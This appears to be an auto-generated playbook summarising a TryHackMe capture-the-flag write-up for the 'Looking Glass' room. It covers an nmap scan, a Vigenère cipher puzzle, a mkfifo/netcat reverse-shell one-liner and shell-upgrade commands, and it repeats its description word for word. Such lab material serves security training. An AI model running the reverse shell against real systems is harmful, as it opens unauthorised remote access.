# Looking Glass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B8923D05C776695D`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Looking-Glass.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Looking-Glass.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Write-up for tryhackme room looking glass. Difficulty Level - Medium Start with Nmap scan As you can see it has a lot ports, apart from OpenSSH (port 22) from port 9000 to port 14000 it have a lot up ports. when we try to connect to the port we get some message. when randomly connecting to port message change from "Lower" to "Higher". So I'm guessing we need to connect to right port, we can easily narrow it down to right port. took some time to connect to right port when we connect it give some cipher text and ask for secret. The correct port is always changing so my port won't work for you. Now we need to decipher the text and find the SECRET. when we look at it we can easily guess it is "Vigenere Cipher" we don't have key but there are some online tool to decipher the text. Vigenere Solver it help to solve poem, and we get the Secret when we enter the secret we get SSH login credential

## Concept

Write-up for tryhackme room looking glass. Difficulty Level - Medium Start with Nmap scan As you can see it has a lot ports, apart from OpenSSH (port 22) from port 9000 to port 14000 it have a lot up ports. when we try to connect to the port we get some message. when randomly connecting to port message change from "Lower" to "Higher". So I'm guessing we need to connect to right port, we can easily narrow it down to right port. took some time to connect to right port when we connect it give some cipher text and ask for secret. The correct port is always changing so my port won't work for you. Now we need to decipher the text and find the SECRET. when we look at it we can easily guess it is "Vigenere Cipher" we don't have key but there are some online tool to decipher the text. Vigenere Solver it help to solve poem, and we get the Secret when we enter the secret we get SSH login credential

## Objective

Reproduce the documented solution for Looking Glass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

nmap, netcat, python, file, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -A -oN allport -p- $IP -T4
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 1234 >/tmp/f
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'

export TERM=xterm
( Press "CTRL + Z" it suspend terminal then enter last command )

stty raw -echo; fg
```

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Looking-Glass.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Looking-Glass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
